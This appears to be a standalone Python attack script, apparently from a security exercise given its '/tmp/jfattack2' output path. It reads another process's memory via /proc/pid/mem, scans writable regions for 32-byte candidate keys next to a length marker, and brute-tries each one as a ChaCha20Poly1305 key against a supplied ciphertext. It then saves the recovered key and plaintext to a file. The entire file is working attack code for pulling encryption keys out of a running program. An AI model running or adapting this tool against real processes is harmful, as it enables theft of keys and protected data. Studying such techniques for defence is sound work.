import sys, json, base64, struct, time
from cryptography.hazmat.primitives.ciphers.aead import ChaCha20Poly1305
pid=int(sys.argv[1]); env=json.load(open(sys.argv[2]))
nonce=base64.b64decode(env['nonce']); ct=base64.b64decode(env['ciphertext'])
pat=struct.pack('<Q',32)
mem=open(f'/proc/{pid}/mem','rb',0)
total=0; tested=0; t0=time.time()
for line in open(f'/proc/{pid}/maps'):
    parts=line.split(); perms=parts[1]
    if 'r' not in perms or 'w' not in perms: continue
    a,b=[int(x,16) for x in parts[0].split('-')]
    if b-a>512*1024*1024: continue
    try:
        mem.seek(a); data=mem.read(b-a)
    except Exception: continue
    total+=len(data)
    start=0
    while True:
        i=data.find(pat,start)
        if i<0: break
        start=i+1
        for delta in (16,):
            p=i+delta
            if p+32<=len(data):
                key=data[p:p+32]
                tested+=1
                try:
                    pt=ChaCha20Poly1305(key).decrypt(nonce,ct,None)
                    print('FOUND', hex(a+p), key.hex(), pt[:160])
                    json.dump({'found':True,'addr':hex(a+p),'key_hex':key.hex(),'plaintext':pt.decode('utf-8','replace')}, open('/tmp/jfattack2/linux_mem_key_heuristic.json','w'))
                    print('SCANNED_MB', total//1024//1024, 'tested', tested, 'sec', round(time.time()-t0,1))
                    sys.exit(0)
                except Exception: pass
print('NO_KEY scannedMB', total//1024//1024, 'tested', tested, 'sec', round(time.time()-t0,1))
